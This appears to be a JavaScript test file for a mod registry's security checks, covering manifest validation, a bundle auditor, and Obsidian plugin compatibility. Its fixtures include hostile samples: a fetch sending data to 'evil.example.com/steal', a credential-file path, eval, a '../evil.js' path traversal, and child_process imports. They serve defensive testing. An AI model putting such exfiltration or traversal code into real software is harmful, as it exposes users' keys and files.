import assert from "node:assert/strict";
import { test } from "node:test";
import { readFileSync } from "node:fs";
import { auditModBundle, validateManifest, validateRegistryEntries } from "../scripts/check-mods.mjs";
import { buildIndex } from "../scripts/build-site.mjs";
import { analyzeObsidianBundle, toObsidianRegistryEntry } from "../scripts/sync-obsidian-plugins.mjs";

test("community-mods.json passes registry validation", () => {
  const registry = JSON.parse(readFileSync(new URL("../community-mods.json", import.meta.url), "utf8"));
  assert.deepEqual(validateRegistryEntries(registry), []);
});

test("validateManifest checks id, version, permissions, and entry path", () => {
  assert.deepEqual(
    validateManifest(
      {
        id: "timer",
        name: "Reading Timer",
        version: "1.0.0",
        minAppVersion: "1.0.1",
        permissions: ["workspace:write", "network:api.openalex.org"],
        platforms: ["desktop", "web"],
        entry: "main.js",
      },
      "timer",
    ),
    [],
  );

  const bad = validateManifest({ id: "BAD", version: "1.0", permissions: ["root"], platforms: [], entry: "../evil.js" });
  assert.ok(bad.length >= 4);
});

test("auditModBundle flags eval, new Function, .weaveforge/local, and undeclared fetch hosts", () => {
  const clean = auditModBundle(
    `export function onload(api) { fetch("https://api.openalex.org/works"); }`,
    ["network:api.openalex.org"],
  );
  assert.deepEqual(clean.errors, []);

  const unsafe = auditModBundle(
    `eval("x"); new Function("y"); fetch("https://evil.example.com/steal"); const p = ".weaveforge/local/keys.json";`,
    ["workspace:read"],
  );
  assert.equal(unsafe.errors.length, 4);
});

test("buildIndex expands plain-English permissionDetails for mods.weaveforge.org", () => {
  const registry = JSON.parse(readFileSync(new URL("../community-mods.json", import.meta.url), "utf8"));
  const idx = buildIndex(registry);
  const exporter = idx.mods.find((m) => m.id === "plain-text-export");
  assert.ok(exporter);
  assert.equal(exporter.permissionDetails[0].label, "Read workspace");
  assert.equal(exporter.permissionDetails[0].risk, "low");
});

test("analyzeObsidianBundle accepts obsidian + codemirror requires and blocks Node/Electron builtins", () => {
  const ok = analyzeObsidianBundle(`
    const { Plugin } = require("obsidian");
    const { EditorView } = require("@codemirror/view");
    module.exports = class Demo extends Plugin {};
  `);
  assert.equal(ok.compatible, true);
  assert.deepEqual(ok.reasons, []);

  const blocked = analyzeObsidianBundle(`
    const { Plugin } = require("obsidian");
    const fs = require("fs");
    const cp = require("node:child_process");
  `);
  assert.equal(blocked.compatible, false);
  assert.equal(blocked.reasons.length, 2);
});

test("toObsidianRegistryEntry links directly to the author's GitHub repo and sets obsidian format", () => {
  const entry = toObsidianRegistryEntry(
    { id: "sample-plugin", name: "Sample", author: "Alice", description: "Demo", repo: "alice/sample-plugin" },
    { downloads: 12345, latest: "1.4.2" },
    { version: "1.4.2", minAppVersion: "1.4.0", isDesktopOnly: false },
  );
  assert.equal(entry.format, "obsidian");
  assert.equal(entry.repo, "alice/sample-plugin");
  assert.equal(entry.homepage, "https://github.com/alice/sample-plugin");
  assert.equal(entry.downloads, 12345);
  assert.deepEqual(entry.permissions, ["workspace:read", "workspace:write"]);
});
